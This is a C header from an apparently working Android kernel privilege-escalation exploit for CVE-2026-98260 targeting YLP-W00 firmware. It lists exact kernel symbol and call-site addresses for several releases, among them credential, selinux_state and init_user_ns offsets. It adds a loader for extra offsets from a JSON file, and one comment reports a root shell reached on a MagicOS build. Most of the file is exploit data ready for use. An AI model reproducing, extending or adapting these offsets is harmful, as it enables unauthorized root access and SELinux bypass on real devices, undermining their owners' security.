/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 */

/*
 * CVE-2026-98260 kernel profiles.
 *
 * The exploit uses compile-time call-site, symbol and structure offsets.  Keep
 * one table for every supported release and select by the exact uname release
 * at runtime, so a single binary/APK can run on both YLP-W00 firmware lines.
 */
#ifndef CVE98260_KERNEL_PROFILE_H
#define CVE98260_KERNEL_PROFILE_H

#include <string.h>
#include <sys/utsname.h>

struct cve98260_profile {
    const char *release;
    const char *label;
    int verified;
    /* Boot-assigned trace event IDs.  Zero means "probe at runtime". */
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long task_site;
    unsigned long long task_low21;
    unsigned long long cred_low21;
    unsigned long long selinux_state;
    unsigned long long root_user;
    unsigned long long init_user_ns;
    unsigned long long init_groups;
    unsigned long long init_ucounts;
};

/* ExtractKit: runtime profile loaded from CVE98260_PROFILE=path (JSON).  Keeps
 * the upstream compile-time table as fallback, so stock releases still work. */
#include <stdio.h>
#include <stdlib.h>
static int ek_json_u64(const char *buf, const char *key, unsigned long long *out)
{
    char pat[96];
    const char *p;
    char *end = NULL;
    snprintf(pat, sizeof(pat), "\"%s\"", key);
    p = strstr(buf, pat);
    if (!p) return -1;
    p = strchr(p, ':');
    if (!p) return -1;
    while (*++p == ' ' || *p == '\t') {}
    *out = strtoull(p, &end, 0);
    return end == p ? -1 : 0;
}
static const struct cve98260_profile *ek_profile_load_file(const char *path)
{
    static struct cve98260_profile p;
    static char buf[8192];
    FILE *f = fopen(path, "r");
    size_t n;
    if (!f) return NULL;
    n = fread(buf, 1, sizeof(buf)-1, f);
    fclose(f);
    buf[n] = 0;
    memset(&p, 0, sizeof(p));
    if (ek_json_u64(buf, "timer_site", &p.timer_site) ||
        ek_json_u64(buf, "timer_low21", &p.timer_low21) ||
        ek_json_u64(buf, "task_site", &p.task_site) ||
        ek_json_u64(buf, "task_low21", &p.task_low21) ||
        ek_json_u64(buf, "cred_low21", &p.cred_low21) ||
        ek_json_u64(buf, "selinux_state", &p.selinux_state) ||
        ek_json_u64(buf, "root_user", &p.root_user) ||
        ek_json_u64(buf, "init_user_ns", &p.init_user_ns) ||
        ek_json_u64(buf, "init_groups", &p.init_groups) ||
        ek_json_u64(buf, "init_ucounts", &p.init_ucounts))
        return NULL;
    p.release = "runtime";
    p.label = "ExtractKit runtime profile (unverified)";
    p.verified = 0;
    return &p;
}
static const struct cve98260_profile cve98260_profiles[] = {
    {
        "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k",
        "YLP-W00 6.12.38 (verified)",
        1,
        318, 319, 322, 324,
        0xffffffc080d99f70ULL, 0x199f70ULL,
        0xffffffc080da63b4ULL, 0x1a63b4ULL,
        0x18a248ULL,
        0xffffffc0826663c8ULL,
        0xffffffc0824017e0ULL,
        0xffffffc082401568ULL,
        0xffffffc082402ca8ULL,
        0xffffffc082403178ULL,
    },
    {
        "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
        "YLP-W00 6.12.58 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08051a110ULL, 0x11a110ULL,
        0xffffffc0801f0d64ULL, 0x1f0d64ULL,
        0x19c474ULL,
        0xffffffc0827e7a60ULL,
        0xffffffc0825723b0ULL,
        0xffffffc082572138ULL,
        0xffffffc082573878ULL,
        0xffffffc082573d48ULL,
    },
    {
        /*
         * MagicOS 11.0.0.117(SP4) OTA boot image:
         * 6.12.58-android16-6-g142ddad31e60-abogki576095858-4k.
         *
         * Runtime verified on 11.0.0.117(SP4): uid0 reached the uid-0
         * shell (ROOT_SHELL_OK) on 2026-11-22.  Call sites were read from
         * the OTA vmlinux:
         *   do_timer_create+0xa8 -> kmem_cache_alloc_noprof, ret 0x51a918
         *   copy_process+0x18c  -> kmem_cache_alloc_node_noprof, ret 0x1f06e0
         *   prepare_creds+0x28  -> kmem_cache_alloc_noprof, ret 0x1935e4
         * selinux_state and the init_* symbols did not move; trace event IDs
         * are left at 0 so the runtime probe must supply them.
         */
        "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
        "YLP-W00 6.12.58 / MagicOS 11.0.0.117(SP4) (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08051a918ULL, 0x11a918ULL,
        0xffffffc0801f06e0ULL, 0x1f06e0ULL,
        0x1935e4ULL,
        0xffffffc0827e7a60ULL,
        0xffffffc0825723b0ULL,
        0xffffffc082572138ULL,
        0xffffffc082573878ULL,
        0xffffffc082573d48ULL,
    },
};

static const struct cve98260_profile *cve98260_active_profile;

static const struct cve98260_profile *cve98260_profile_select(void)
{
    struct utsname u;
    const char *path = getenv("CVE98260_PROFILE");
    if (path) {
        const struct cve98260_profile *p = ek_profile_load_file(path);
        if (p) return p;
    }
    size_t i;

    if (uname(&u) != 0)
        return NULL;
    for (i = 0; i < sizeof(cve98260_profiles) / sizeof(cve98260_profiles[0]); i++)
        if (!strcmp(u.release, cve98260_profiles[i].release))
            return &cve98260_profiles[i];
    return NULL;
}

#endif /* CVE98260_KERNEL_PROFILE_H */
